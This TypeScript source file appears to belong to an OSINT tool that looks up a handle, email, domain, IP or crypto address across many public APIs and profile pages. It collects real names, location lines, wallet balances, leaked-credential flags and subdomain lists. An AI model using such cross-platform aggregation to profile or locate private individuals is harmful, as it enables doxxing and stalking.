      { k: "encoding", v: chain === "eth" ? "hex · 20 bytes" : addr.startsWith("bc1") || addr.startsWith("ltc1") ? "bech32 · segwit" : "base58", mono: true },
    ];
    let status: ModStatus = "ok";
    try {
      const j = await jfetch(`https://api.blockcypher.com/v1/${chain}/main/addrs/${addr}/balance`, undefined, 8000);
      const div = chain === "eth" ? 1e18 : 1e8;
      rows.push({ k: "balance", v: `${(j.balance / div).toFixed(chain === "eth" ? 6 : 8)} ${names[chain].slice(0, 3).toUpperCase()}`, mono: true });
      rows.push({ k: "total seen", v: `${(j.total_received / div).toFixed(chain === "eth" ? 4 : 6)}`, mono: true });
      rows.push({ k: "tx count", v: String(j.n_tx), mono: true });
    } catch {
      let recovered = false;
      if (chain === "btc") {
        try {
          const j = await jfetch(`https://mempool.space/api/address/${addr}`, undefined, 7000);
          const bal = (j.chain_stats.funded_txo_sum - j.chain_stats.spent_txo_sum) / 1e8;
          rows.push({ k: "balance", v: `${bal.toFixed(8)} BTC`, mono: true });
          rows.push({ k: "tx count", v: String(j.chain_stats.tx_count), mono: true });
          rows.push({ k: "ledger via", v: "mirror ledger", mono: true });
          recovered = true;
        } catch {
          try {
            const j = await jfetch(`https://blockchain.info/rawaddr/${addr}?limit=1`, undefined, 7000);
            rows.push({ k: "balance", v: `${(j.final_balance / 1e8).toFixed(8)} BTC`, mono: true });
            rows.push({ k: "total seen", v: `${(j.total_received / 1e8).toFixed(6)}`, mono: true });
            rows.push({ k: "tx count", v: String(j.n_tx), mono: true });
            rows.push({ k: "ledger via", v: "mirror ledger", mono: true });
            recovered = true;
          } catch { /* fall through */ }
        }
      } else if (chain === "eth") {
        try {
          const j = await jfetch(`https://api.blockchair.com/ethereum/dashboards/address/${addr}`, undefined, 7000);
          const a = j.data?.[addr.toLowerCase()]?.address;
          if (a) {
            rows.push({ k: "balance", v: `${(Number(a.balance) / 1e18).toFixed(6)} ETH`, mono: true });
            rows.push({ k: "tx count", v: String(a.transaction_count ?? "—"), mono: true });
            rows.push({ k: "ledger via", v: "mirror ledger", mono: true });
            recovered = true;
          }
        } catch { /* fall through */ }
      }
      if (!recovered) {
        status = "warn";
        rows.push({ k: "ledger", v: "balance APIs rate-limited — use explorers" });
      }
    }
    const links: PivotLink[] = chain === "eth"
      ? [
          { label: "Etherscan", url: `https://etherscan.io/address/${addr}` },
          { label: "Debank", url: `https://debank.com/profile/${addr}` },
          { label: "Arkham", url: `https://platform.arkhamintelligence.com/explorer/address/${addr}` },
        ]
      : chain === "btc"
        ? [
            { label: "Blockchain.com", url: `https://www.blockchain.com/explorer/addresses/btc/${addr}` },
            { label: "Blockchair", url: `https://blockchair.com/bitcoin/address/${addr}` },
            { label: "WalletExplorer", url: `https://www.walletexplorer.com/address/${addr}` },
            { label: "OXT", url: `https://oxt.me/address/${addr}` },
          ]
        : [{ label: "Blockchair", url: `https://blockchair.com/litecoin/address/${addr}` }];
    return { id: uid(), title: "Chain footprint", source: "ledger", status, conf: 85, rows, links };
  };
}

/* ============================= extended live sources ============================= */

function gitlabMod(q: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://gitlab.com/api/v4/users?username=${encodeURIComponent(q)}`, undefined, 6000);
      const u = Array.isArray(j) ? j[0] : null;
      if (!u) return { id: uid(), title: "GitLab", source: "live", status: "warn", rows: [{ k: "account", v: "no match" }] };
      return {
        id: uid(), title: "GitLab", source: "live", status: "ok", conf: 97,
        rows: [
          { k: "id", v: String(u.id), mono: true },
          { k: "name", v: u.name ?? "—" },
          { k: "state", v: u.state ?? "—" },
          ...(u.location ? [{ k: "city / location", v: String(u.location) }] : []),
          ...(u.bio ? [{ k: "bio", v: String(u.bio).slice(0, 150) }] : []),
          ...(u.created_at ? [{ k: "created", v: String(u.created_at).slice(0, 10), mono: true }] : []),
          ...(typeof u.followers === "number" ? [{ k: "followers", v: String(u.followers), mono: true }] : []),
        ],
        images: u.avatar_url ? [{ label: "avatar", url: String(u.avatar_url).startsWith("/") ? "https://gitlab.com" + u.avatar_url : String(u.avatar_url) }] : [],
        links: [{ label: "Profile", url: u.web_url ?? `https://gitlab.com/${q}` }],
        tags: ["account confirmed"],
      };
    } catch {
      return { id: uid(), title: "GitLab", source: "live", status: "err", rows: [{ k: "status", v: "api unreachable" }], links: [{ label: "Profile", url: `https://gitlab.com/${encodeURIComponent(q)}` }] };
    }
  };
}

function keybaseMod(q: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://keybase.io/_/api/1.0/user/lookup.json?usernames=${encodeURIComponent(q)}`, undefined, 6000);
      const u = j.them?.[0];
      if (!u) return { id: uid(), title: "Keybase", source: "live", status: "warn", rows: [{ k: "account", v: "no record" }] };
      const proofs = u.proofs_summary?.all?.length ?? 0;
      return {
        id: uid(), title: "Keybase", source: "live", status: "ok", conf: 98,
        rows: [
          { k: "id", v: String(u.id ?? "—"), mono: true },
          { k: "created", v: u.basics?.ctime ? new Date(u.basics.ctime * 1000).toISOString().slice(0, 10) : "—", mono: true },
          ...(u.profile?.full_name ? [{ k: "name", v: String(u.profile.full_name) }] : []),
          ...(u.profile?.location ? [{ k: "location", v: String(u.profile.location) }] : []),
          { k: "linked proofs", v: `${proofs} social proofs on file`, mono: true },
          ...(u.profile?.bio ? [{ k: "bio", v: String(u.profile.bio).slice(0, 110) }] : []),
        ],
        images: u.profile?.pic_url ? [{ label: "avatar", url: String(u.profile.pic_url) }] : [],
        links: [{ label: "Profile", url: `https://keybase.io/${u.basics?.username ?? q}` }],
        tags: proofs > 0 ? ["identity anchor", `${proofs} proofs`] : ["account confirmed"],
      };
    } catch {
      return { id: uid(), title: "Keybase", source: "live", status: "err", rows: [{ k: "status", v: "api unreachable" }], links: [{ label: "Profile", url: `https://keybase.io/${encodeURIComponent(q)}` }] };
    }
  };
}

function chessMod(q: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://api.chess.com/pub/player/${encodeURIComponent(q.toLowerCase())}`, undefined, 5500);
      return {
        id: uid(), title: "Chess.com", source: "live", status: "ok", conf: 95,
        rows: [
          { k: "player id", v: String(j.player_id ?? "—"), mono: true },
          { k: "joined", v: j.joined ? new Date(j.joined * 1000).toISOString().slice(0, 10) : "—", mono: true },
          { k: "last online", v: j.last_online ? new Date(j.last_online * 1000).toISOString().slice(0, 10) : "—", mono: true },
          { k: "status", v: j.status ?? "—" },
          ...(j.title ? [{ k: "title", v: String(j.title) }] : []),
          ...(j.location ? [{ k: "location", v: String(j.location) }] : []),
          ...(j.name ? [{ k: "name", v: String(j.name) }] : []),
        ],
        images: j.avatar ? [{ label: "avatar", url: String(j.avatar) }] : [],
        links: [{ label: "Profile", url: j.url ?? `https://chess.com/member/${q}` }],
      };
    } catch (e: any) {
      const gone = String(e.message).includes("404");
      return { id: uid(), title: "Chess.com", source: "live", status: gone ? "warn" : "err", rows: [{ k: "account", v: gone ? "no match" : "api unreachable" }] };
    }
  };
}

function lichessMod(q: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://lichess.org/api/user/${encodeURIComponent(q)}`, undefined, 5500);
      const games = Object.values(j.perfs ?? {}).reduce((a: number, p: any) => a + (p.games ?? 0), 0);
      return {
        id: uid(), title: "Lichess", source: "live", status: "ok", conf: 95,
        rows: [
          { k: "created", v: j.createdAt ? new Date(j.createdAt).toISOString().slice(0, 10) : "—", mono: true },
          { k: "seen", v: j.seenAt ? new Date(j.seenAt).toISOString().slice(0, 10) : "—", mono: true },
          { k: "games", v: String(games), mono: true },
          { k: "playtime", v: j.playTime?.total ? `${Math.round(j.playTime.total / 3600)}h` : "—", mono: true },
          ...(j.profile?.country ? [{ k: "country", v: String(j.profile.country) }] : []),
          ...(j.title ? [{ k: "title", v: String(j.title) }] : []),
        ],
        links: [{ label: "Profile", url: `https://lichess.org/@/${j.username ?? q}` }],
      };
    } catch (e: any) {
      const gone = String(e.message).includes("404");
      return { id: uid(), title: "Lichess", source: "live", status: gone ? "warn" : "err", rows: [{ k: "account", v: gone ? "no match" : "api unreachable" }] };
    }
  };
}

function minecraftMod(q: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://playerdb.co/api/player/minecraft/${encodeURIComponent(q)}`, undefined, 6000);
      const p = j?.data?.player;
      if (j.success !== true || !p) return { id: uid(), title: "Minecraft", source: "player registry", status: "warn", rows: [{ k: "account", v: "no premium account" }] };
      return {
        id: uid(), title: "Minecraft", source: "player registry", status: "ok", conf: 96,
        rows: [
          { k: "username", v: p.username ?? q, mono: true },
          { k: "uuid", v: p.id ?? "—", mono: true },
          { k: "trimmed uuid", v: p.raw_id ?? "—", mono: true },
        ],
        images: p.avatar ? [{ label: "avatar", url: String(p.avatar) }] : [],
        links: [
          { label: "NameMC", url: `https://namemc.com/profile/${encodeURIComponent(q)}` },
          ...(p.avatar ? [{ label: "Skin", url: String(p.avatar) }] : []),
        ],
        tags: ["account confirmed"],
      };
    } catch {
      return { id: uid(), title: "Minecraft", source: "player registry", status: "err", rows: [{ k: "status", v: "api unreachable" }], links: [{ label: "NameMC", url: `https://namemc.com/profile/${encodeURIComponent(q)}` }] };
    }
  };
}

function steamMod(q: string): Mod {
  return async () => {
    try {
      const xml = await relayedText(`https://steamcommunity.com/id/${encodeURIComponent(q)}?xml=1`, 6500);
      const doc = new DOMParser().parseFromString(xml, "text/xml");
      const grab = (t: string) => doc.getElementsByTagName(t)[0]?.textContent?.trim() ?? "";
      if (grab("error") || !grab("steamID64")) {
        return { id: uid(), title: "Steam", source: "profile relay", status: "warn", rows: [{ k: "vanity url", v: "no profile at this id" }], links: [{ label: "Search", url: `https://steamcommunity.com/search/users/#text=${encodeURIComponent(q)}` }] };
      }
      return {
        id: uid(), title: "Steam", source: "profile relay", status: "ok", conf: 94,
        rows: [
          { k: "steamID64", v: grab("steamID64"), mono: true },
          { k: "persona", v: grab("steamID") || "—" },
          { k: "state", v: grab("onlineState") || "—" },
          { k: "member since", v: grab("memberSince") || "—", mono: true },
          { k: "privacy", v: grab("privacyState") || "—" },
          ...(grab("realname") ? [{ k: "real name", v: grab("realname") }] : []),
          ...(grab("location") ? [{ k: "location", v: grab("location") }] : []),
        ],
        images: grab("avatarFull") ? [{ label: "avatar", url: grab("avatarFull") }] : [],
        links: [
          { label: "Profile", url: `https://steamcommunity.com/id/${encodeURIComponent(q)}` },
          { label: "SteamID.uk", url: `https://steamid.uk/profile/${grab("steamID64")}` },
          { label: "SteamHistory", url: `https://steamhistory.net/id/${grab("steamID64")}` },
        ],
        tags: ["profile resolved"],
      };
    } catch {
      return { id: uid(), title: "Steam", source: "profile relay", status: "err", rows: [{ k: "status", v: "relays refused" }], links: [{ label: "Search", url: `https://steamcommunity.com/search/users/#text=${encodeURIComponent(q)}` }] };
    }
  };
}

/* fetch a public profile page through the read relays and pull its OpenGraph */
async function pageMeta(url: string): Promise<{ ok: boolean; title?: string; desc?: string }> {
  try {
    /* The reader's default rule rejects HTML bodies — every text-shape caller
       (dorks, tiktok, discord.dog) wants prose, not markup. This reader needs
       the opposite: the document head that carries og:/title tags, so accept a
       body that actually contains meta/title markup. Without this, every
       focused profile page (Twitch, YouTube, Telegram, Linktree, SoundCloud)
       was refused by its own reader and reported "no public profile". */
    const txt = await relayedText(url, 7000, (t) => /<(meta|title)[\s>]/i.test(t));
    if (!txt || txt.length < 200) return { ok: false };
    const pick = (res: RegExp[]) => {
      for (const re of res) {
        const m = txt.match(re);
        const v = m?.[1]?.trim();
        if (v) return v;
      }
      return undefined;
    };
    const title = pick([
      /<meta[^>]+property=["']og:title["'][^>]+content=["']([^"']+)["']/i,
      /<meta[^>]+content=["']([^"']+)["'][^>]+property=["']og:title["']/i,
      /<title[^>]*>([^<]{2,140})<\/title>/i,
    ]);
    const desc = pick([
      /<meta[^>]+property=["']og:description["'][^>]+content=["']([^"']+)["']/i,
      /<meta[^>]+content=["']([^"']+)["'][^>]+property=["']og:description["']/i,
      /<meta[^>]+name=["']description["'][^>]+content=["']([^"']+)["']/i,
    ]);
    if (!title && !desc) return { ok: false };
    if (/page not found|404 not found|doesn.t exist|could not find/i.test(`${title ?? ""} ${desc ?? ""}`)) return { ok: false };
    return { ok: true, title, desc };
  } catch { return { ok: false }; }
}

function metaMod(opts: {
  title: string; handle: string; url: string; linkLabel?: string;
  cityFrom?: "title" | "desc";
}): Mod {
  return async () => {
    const m = await pageMeta(opts.url);
    if (!m.ok) {
      return {
        id: uid(), title: opts.title, source: "relay", status: "warn",
        rows: [{ k: "account", v: "no public profile at this handle" }],
        links: [{ label: opts.linkLabel ?? opts.title, url: opts.url }],
      };
    }
    const rows: Row[] = [{ k: "handle", v: "@" + opts.handle, mono: true }];
    if (m.title) rows.push({ k: "name", v: m.title.slice(0, 120) });
    if (m.desc) rows.push({ k: "public bio", v: m.desc.slice(0, 170) });
    /* many profile pages put the city right in the og line — surface it verbatim */
    const city = (m.desc ?? m.title ?? "").match(/\b([A-Z][\w .'-]{2,40},\s*[A-Z]{2,3}\b|^[A-Z][\w .'-]{2,30}$)/);
    if (opts.cityFrom && city) rows.push({ k: "city / location line", v: city[1].trim() });
    return {
      id: uid(), title: opts.title, source: "profile page", status: "ok", conf: 84, rows,
      links: [{ label: opts.linkLabel ?? "Profile", url: opts.url }],
      tags: ["public page"],
    };
  };
}

function blueskyMod(q: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://public.api.bsky.app/xrpc/app.bsky.actor.getProfile?actor=${encodeURIComponent(q)}`);
      if (!j?.did) throw new Error("no profile");
      const rows: Row[] = [
        { k: "name", v: j.displayName ?? "—" },
        { k: "handle", v: "@" + (j.handle ?? q), mono: true },
        { k: "did", v: String(j.did), mono: true },
        { k: "followers / following", v: `${j.followersCount ?? 0} / ${j.followingCount ?? 0}`, mono: true },
        { k: "posts", v: String(j.postsCount ?? 0), mono: true },
      ];
      if (j.createdAt) rows.push({ k: "created", v: String(j.createdAt).slice(0, 10), mono: true });
      if (j.description) rows.push({ k: "bio", v: String(j.description).slice(0, 160) });
      return {
        id: uid(), title: "Bluesky", source: "live api", status: "ok", conf: 95, rows,
        images: j.avatar ? [{ label: "avatar", url: String(j.avatar) }] : [],
        links: [{ label: "Profile", url: `https://bsky.app/profile/${j.handle ?? q}` }],
        tags: ["account confirmed"],
      };
    } catch (error) {
      const missing = /HTTP 400\b|HTTP 404\b/.test(String((error as Error)?.message ?? ""));
      return {
        id: uid(), title: "Bluesky", source: "live api", status: missing ? "warn" : "err",
        rows: [{ k: "account", v: missing ? "no matching profile returned" : "public API unavailable; no negative result" }],
        links: [{ label: "Bluesky", url: `https://bsky.app/profile/${encodeURIComponent(q)}` }],
      };
    }
  };
}

function twitchMod(q: string): Mod {
  return metaMod({ title: "Twitch", handle: q, url: `https://www.twitch.tv/${q}`, linkLabel: "Channel", cityFrom: "desc" });
}
function youtubeChannelMod(q: string): Mod {
  return async () => {
    const m = await pageMeta(`https://www.youtube.com/@${q}`);
    if (!m.ok) {
      return {
        id: uid(), title: "YouTube channel", source: "relay", status: "warn",
        rows: [{ k: "channel", v: "no public channel at this handle" }],
        links: [{ label: "YouTube", url: `https://www.youtube.com/@${encodeURIComponent(q)}` }],
      };
    }
    const blob = `${m.title ?? ""} ${m.desc ?? ""}`;
    const subs = blob.match(/([\d.,KM]+)\s*subscribers/i)?.[1];
    const videos = blob.match(/([\d.,KM]+)\s*videos/i)?.[1];
    const views = blob.match(/([\d.,KM]+)\s*views/i)?.[1];
    const rows: Row[] = [{ k: "handle", v: "@" + q, mono: true }];
    if (m.title) rows.push({ k: "channel", v: m.title.replace(/\s*-\s*YouTube$/i, "").slice(0, 120) });
    if (subs) rows.push({ k: "subscribers", v: subs, mono: true });
    if (videos) rows.push({ k: "videos", v: videos, mono: true });
    if (views) rows.push({ k: "views", v: views, mono: true });
    if (m.desc) rows.push({ k: "about", v: m.desc.slice(0, 170) });
    return {
      id: uid(), title: "YouTube channel", source: "channel page", status: "ok", conf: 86, rows,
      links: [{ label: "Channel", url: `https://www.youtube.com/@${encodeURIComponent(q)}` }],
      tags: ["public page"],
    };
  };
}
function telegramMod(q: string): Mod {
  return metaMod({ title: "Telegram", handle: q, url: `https://t.me/${q}`, linkLabel: "Channel" });
}
function linktreeMod(q: string): Mod {
  return metaMod({ title: "Linktree", handle: q, url: `https://linktr.ee/${q}`, cityFrom: "desc" });
}
function soundcloudMod(q: string): Mod {
  return metaMod({ title: "SoundCloud", handle: q, url: `https://soundcloud.com/${q}`, cityFrom: "desc" });
}

function tiktokLiveMod(q: string): Mod {
  return async () => {
    const r = await tiktokRelay(q);
    if (r) return r;
    /* second source: TikTok's own oEmbed endpoint through the read relays */
    try {
      const j = await relayedJson(
        `https://www.tiktok.com/oembed?url=${encodeURIComponent(`https://www.tiktok.com/@${q}`)}`,
        7000,
      );
      if (j?.title) {
        return {
          id: uid(), title: "TikTok", source: "oembed", status: "ok", conf: 82,
          rows: [
            { k: "handle", v: "@" + q, mono: true },
            { k: "title", v: String(j.title).slice(0, 140) },
            ...(j.author_name ? [{ k: "author", v: String(j.author_name) }] : []),
            ...(j.author_unique_id ? [{ k: "unique id", v: String(j.author_unique_id), mono: true }] : []),
          ],
          images: j.thumbnail_url ? [{ label: "thumb", url: String(j.thumbnail_url) }] : [],
          links: [{ label: "Profile", url: `https://www.tiktok.com/@${encodeURIComponent(q)}` }],
          tags: ["oembed relay"],
        };
      }
    } catch { /* fall through to the public profile page */ }
    /* third source: the public profile page through the read relays — its
       rehydration payload carries the same identity and stats fields */
    try {
      const html = await relayedText(`https://www.tiktok.com/@${encodeURIComponent(q)}`, 7500,
        (text) => text.includes("__UNIVERSAL_DATA_FOR_REHYDRATION__") || text.includes('"uniqueId"'));
      const payload = /<script[^>]+id="__UNIVERSAL_DATA_FOR_REHYDRATION__"[^>]*>([\s\S]*?)<\/script>/.exec(html)?.[1];
      if (payload) {
        const scope = JSON.parse(payload)?.__DEFAULT_SCOPE__?.["webapp.user-detail"];
        const user = scope?.userInfo?.user;
        const stats = scope?.userInfo?.stats;
        if (user?.uniqueId) {
          return {
            id: uid(), title: "TikTok", source: "profile page", status: "ok", conf: 80,
            rows: [
              { k: "name", v: String(user.nickname ?? "—").slice(0, 80) },
              { k: "handle", v: "@" + user.uniqueId, mono: true },
              ...(user.signature ? [{ k: "bio", v: String(user.signature).slice(0, 160) }] : []),
              ...(stats ? [{ k: "followers / likes", v: `${stats.followerCount ?? 0} / ${stats.heartCount ?? 0}`, mono: true }] : []),
              ...(stats ? [{ k: "videos", v: String(stats.videoCount ?? 0), mono: true }] : []),
              ...(user.verified ? [{ k: "verified", v: "yes" }] : []),
            ],
            images: user.avatarThumb ? [{ label: "avatar", url: String(user.avatarThumb) }] : [],
            links: [{ label: "Profile", url: `https://www.tiktok.com/@${encodeURIComponent(q)}` }],
            tags: ["profile page relay"],
          };
        }
      }
    } catch { /* every source down — honest state below */ }
    return {
      id: uid(), title: "TikTok", source: "relay", status: "warn",
      rows: [{ k: "relay", v: "tikwm, oEmbed and profile page all refused — retry shortly" }],
      links: [{ label: "Profile", url: `https://www.tiktok.com/@${encodeURIComponent(q)}` }],
    };
  };
}

/* ---- npm: real registry lookup (maintainer search) ---- */
function npmMod(q: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://registry.npmjs.org/-/v1/search?text=maintainer:${encodeURIComponent(q)}&size=5`);
      const objs = Array.isArray(j?.objects) ? j.objects : [];
      const total = Number(j?.total ?? objs.length);
      if (!total) {
        return {
          id: uid(), title: "npm", source: "registry", status: "warn",
          rows: [{ k: "packages", v: "no packages maintained by this handle" }],
          links: [{ label: "npm search", url: `https://www.npmjs.com/search?q=maintainer:${encodeURIComponent(q)}` }],
        };
      }
      const rows: Row[] = [{ k: "maintained", v: `${total} package${total === 1 ? "" : "s"}`, mono: true }];
      for (const o of objs.slice(0, 5)) {
        const p = o?.package ?? {};
        const wk = p?.downloads?.weekly;
        rows.push({
          k: "package",
          v: `${p.name ?? "?"} · v${p.version ?? "?"}${typeof wk === "number" ? ` · ${wk}/wk` : ""}`,
          mono: true,
        });
      }
      return {
        id: uid(), title: "npm", source: "registry", status: "ok", conf: 94, rows,
        links: [
          { label: "npm", url: `https://www.npmjs.com/search?q=maintainer:${encodeURIComponent(q)}` },
          ...(objs[0]?.package?.links?.npm ? [{ label: "top package", url: String(objs[0].package.links.npm) }] : []),
        ],
        tags: ["registry confirmed"],
      };
    } catch {
      return {
        id: uid(), title: "npm", source: "registry", status: "warn",
        rows: [{ k: "status", v: "npm registry unreachable — retry the lookup" }],
        links: [{ label: "npm search", url: `https://www.npmjs.com/search?q=maintainer:${encodeURIComponent(q)}` }],
      };
    }
  };
}

/* ---- dev.to: real profile lookup ---- */
function devtoMod(q: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://dev.to/api/users/by_username.json?username=${encodeURIComponent(q)}`);
      if (!j?.username) throw new Error("no profile");
      const rows: Row[] = [
        { k: "name", v: j.name ?? j.username },
        { k: "handle", v: "@" + j.username, mono: true },
      ];
      if (j.location) rows.push({ k: "location", v: j.location });
      if (j.joined_at) rows.push({ k: "joined", v: String(j.joined_at).slice(0, 10), mono: true });
      if (j.bio) rows.push({ k: "bio", v: String(j.bio).slice(0, 140) });
      if (j.github_username) rows.push({ k: "github", v: String(j.github_username), mono: true });
      if (j.twitter_username) rows.push({ k: "twitter", v: "@" + String(j.twitter_username), mono: true });
      return {
        id: uid(), title: "dev.to", source: "live api", status: "ok", conf: 93, rows,
        images: j.profile_image ? [{ label: "avatar", url: String(j.profile_image) }] : [],
        links: [
          { label: "Profile", url: `https://dev.to/${j.username}` },
          ...(j.website_url ? [{ label: "site", url: String(j.website_url) }] : []),
        ],
        tags: ["account confirmed"],
      };
    } catch {
      return {
        id: uid(), title: "dev.to", source: "live api", status: "warn",
        rows: [{ k: "account", v: "no dev.to profile at this handle" }],
        links: [{ label: "dev.to", url: `https://dev.to/${encodeURIComponent(q)}` }],
      };
    }
  };
}

function emailrepMod(email: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://emailrep.io/${encodeURIComponent(email)}`, undefined, 6000);
      const d = j.details ?? {};
      return {
        id: uid(), title: "Reputation", source: "reputation index", status: j.suspicious ? "warn" : "ok", conf: 86,
        rows: [
          { k: "reputation", v: String(j.reputation ?? "—") },
          { k: "suspicious", v: String(!!j.suspicious) },
          { k: "references", v: `${j.references ?? 0} indexed sightings`, mono: true },
          { k: "credentials leaked", v: String(!!d.credentials_leaked) },
          { k: "blacklisted", v: String(!!d.blacklisted) },
          ...(d.first_seen ? [{ k: "first seen", v: String(d.first_seen), mono: true }] : []),
        ],
        links: [{ label: "Reputation", url: `https://emailrep.io/${encodeURIComponent(email)}` }],
        tags: d.credentials_leaked ? ["credential exposure"] : [],
      };
    } catch {
      return { id: uid(), title: "Reputation", source: "reputation index", status: "warn", rows: [{ k: "status", v: "quota reached — pivot manually" }], links: [{ label: "Reputation", url: `https://emailrep.io/${encodeURIComponent(email)}` }] };
    }
  };
}

function certMod(domain: string): Mod {
  return async () => {
    try {
      let j: any;
      try { j = await jfetch(`https://crt.sh/?q=%25.${encodeURIComponent(domain)}&output=json`, undefined, 9000); }
      catch { j = await relayedJson(`https://crt.sh/?q=%25.${encodeURIComponent(domain)}&output=json`, 9000); }
      const firstSeen = new Map<string, string>();
      const issuers = new Map<string, number>();
      let earliest = "", total = 0, wild = 0;
      for (const c of (Array.isArray(j) ? j : []).slice(0, 600)) {
        total++;
        const nb = String(c.not_before ?? "").slice(0, 10);
        if (nb && (!earliest || nb < earliest)) earliest = nb;
        const issuer = String(c.issuer_name ?? "").match(/O=([^,]+)/)?.[1]?.trim();
        if (issuer) issuers.set(issuer, (issuers.get(issuer) ?? 0) + 1);
        String(c.name_value ?? "").split("\n").forEach((n: string) => {
          const raw = n.toLowerCase().trim();
          if (raw.startsWith("*.")) wild++;
          const clean = raw.replace(/^\*\./, "");
          if (clean.endsWith(domain) && (!firstSeen.has(clean) || (nb && nb < (firstSeen.get(clean) ?? "9999")))) firstSeen.set(clean, nb);
        });
      }
      if (!firstSeen.size) return { id: uid(), title: "Certificate ledger", source: "certificate logs", status: "warn", rows: [{ k: "certificates", v: "none logged" }] };
      const hosts = [...firstSeen.entries()].sort((a, b) => (a[1] < b[1] ? -1 : 1));
      const topIssuer = [...issuers.entries()].sort((a, b) => b[1] - a[1])[0]?.[0] ?? "—";
      const subs = hosts.filter(([h]) => h !== domain);
      return {
        id: uid(), title: "Certificate ledger", source: "certificate logs", status: "ok", conf: 97,
        rows: [
          { k: "certificates", v: `${total} logged · ${wild} wildcard`, mono: true },
          { k: "unique hosts", v: String(firstSeen.size), mono: true },
          { k: "first issued", v: earliest || "—", mono: true },
          { k: "dominant CA", v: topIssuer },
        ],
        list: hosts.slice(0, 14).map(([h, d]) => ({ a: h, b: d || "—" })),
        links: [
          { label: "Full CT log", url: `https://crt.sh/?q=%25.${domain}` },
          { label: "Subdomain dork", url: `https://www.google.com/search?q=site:${domain}+-www` },
        ],
        tags: [`${subs.length} subdomains`, "CT ledger"],
      };
    } catch {
      return { id: uid(), title: "Certificate ledger", source: "certificate logs", status: "warn", rows: [{ k: "status", v: "CT log slow / relay refused" }], links: [{ label: "Full CT log", url: `https://crt.sh/?q=%25.${domain}` }] };
    }
  };
}

function waybackMod(domain: string): Mod {
  return async () => {
    try {
      const first = await jfetch(`https://web.archive.org/cdx/search/cdx?url=${encodeURIComponent(domain)}&output=json&fl=timestamp&limit=1`, undefined, 7000);
      const last = await jfetch(`https://web.archive.org/cdx/search/cdx?url=${encodeURIComponent(domain)}&output=json&fl=timestamp&limit=-1`, undefined, 7000);
      const f = first?.[1]?.[0], l = last?.[1]?.[0];
      const fmt = (t: string) => `${t.slice(0, 4)}-${t.slice(4, 6)}-${t.slice(6, 8)}`;
      if (!f) return { id: uid(), title: "Time machine", source: "web archive", status: "warn", rows: [{ k: "captures", v: "never archived" }] };
      return {
        id: uid(), title: "Time machine", source: "web archive", status: "ok", conf: 98,
        rows: [
          { k: "first capture", v: fmt(f), mono: true },
          { k: "last capture", v: l ? fmt(l) : fmt(f), mono: true },
        ],
        links: [
          { label: "Oldest snapshot", url: `https://web.archive.org/web/${f}/${domain}` },
          { label: "Calendar", url: `https://web.archive.org/web/*/${domain}` },
        ],
        tags: ["history on file"],
      };
    } catch {
      return { id: uid(), title: "Time machine", source: "web archive", status: "warn", rows: [{ k: "status", v: "cdx api slow" }], links: [{ label: "Wayback", url: `https://web.archive.org/web/*/${domain}` }] };
    }
  };
}

function revIpMod(ip: string): Mod {
  return async () => {
    try {
      const txt = await jtext(`https://api.hackertarget.com/reverseiplookup/?q=${encodeURIComponent(ip)}`, 7000);
      if (/error|api count exceeded|no dns/i.test(txt.trim())) {
        return { id: uid(), title: "Reverse IP neighbors", source: "neighbor index", status: "warn", rows: [{ k: "result", v: txt.trim().slice(0, 80) }], links: [{ label: "YouGetSignal", url: `https://www.yougetsignal.com/tools/web-sites-on-web-server/` }] };
      }
      const hosts = txt.trim().split("\n").map((s) => s.trim()).filter((h) => h && !h.endsWith(".arpa"));
      if (!hosts.length) {
        return { id: uid(), title: "Reverse IP neighbors", source: "neighbor index", status: "warn", rows: [{ k: "neighbors", v: "no co-hosted domains found" }] };
      }
      return {
        id: uid(), title: "Reverse IP neighbors", source: "neighbor index", status: "ok", conf: 90,
        rows: [
          { k: "hosted domains", v: String(hosts.length), mono: true },
          ...hosts.slice(0, 8).map((h, i) => ({ k: `host ${i + 1}`, v: h, mono: true })),
        ],
        links: [{ label: "Full list", url: `https://api.hackertarget.com/reverseiplookup/?q=${ip}` }],
        tags: [hosts.length > 20 ? "shared hosting" : "dedicated / small host"],
      };
    } catch {
      return { id: uid(), title: "Reverse IP neighbors", source: "neighbor index", status: "warn", rows: [{ k: "status", v: "api unreachable" }] };
    }
  };
}

/* ============================= discord deep lookup ============================= */

export function discordAvatarUrl(id: string, hash: string | null | undefined): string {
  if (hash) return `https://cdn.discordapp.com/avatars/${id}/${hash}.png?size=1024`;
  try { return `https://cdn.discordapp.com/embed/avatars/${Number((BigInt(id) >> 22n) % 6n)}.png`; }
  catch { return "https://cdn.discordapp.com/embed/avatars/0.png"; }
}

/** Normalize badge arrays from extended/base profiles and decode public flags. */
export function discordBadgeLabels(...profiles: any[]): string[] {
  const labels = new Map<string, string>();
  const add = (value: string) => {
    const label = value.trim().slice(0, 150);
    if (label) labels.set(label.toLowerCase(), label);
  };
  const publicBadges: Array<[number, string]> = [
    [0, "Discord Staff"], [1, "Partnered Server Owner"], [2, "HypeSquad Events"],
    [3, "Bug Hunter Level 1"], [6, "HypeSquad Bravery"], [7, "HypeSquad Brilliance"],
    [8, "HypeSquad Balance"], [9, "Early Supporter"], [14, "Bug Hunter Level 2"],
    [16, "Verified Bot"], [17, "Early Verified Bot Developer"], [18, "Discord Certified Moderator"],
    [22, "Active Developer"],
  ];
  for (const p of profiles) {
    if (!p || typeof p !== "object") continue;
    for (const badges of [p.badges, p.user?.badges, p.user_profile?.badges]) {
      if (!Array.isArray(badges)) continue;
      for (const badge of badges) {
        if (typeof badge === "string") add(badge);
        else if (badge && typeof badge === "object") {
          const text = [badge.description, badge.name, badge.id].find(v => typeof v === "string" && v.trim());
          if (text) add(text);
        }
      }
    }
    // Do not interpret private/internal flags as public profile badges.
    for (const value of [p.public_flags, p.user?.public_flags]) {
      if (!((typeof value === "number" && Number.isSafeInteger(value) && value >= 0) || (typeof value === "string" && /^\d{1,20}$/.test(value)))) continue;
      const flags = BigInt(value);
      for (const [bit, label] of publicBadges) if ((flags & (1n << BigInt(bit))) !== 0n) add(label);
    }
  }
  return [...labels.values()];
}

// Documented by https://github.com/nichtlegacy/discord-presence-api/blob/main/src/lib/dcdn.ts
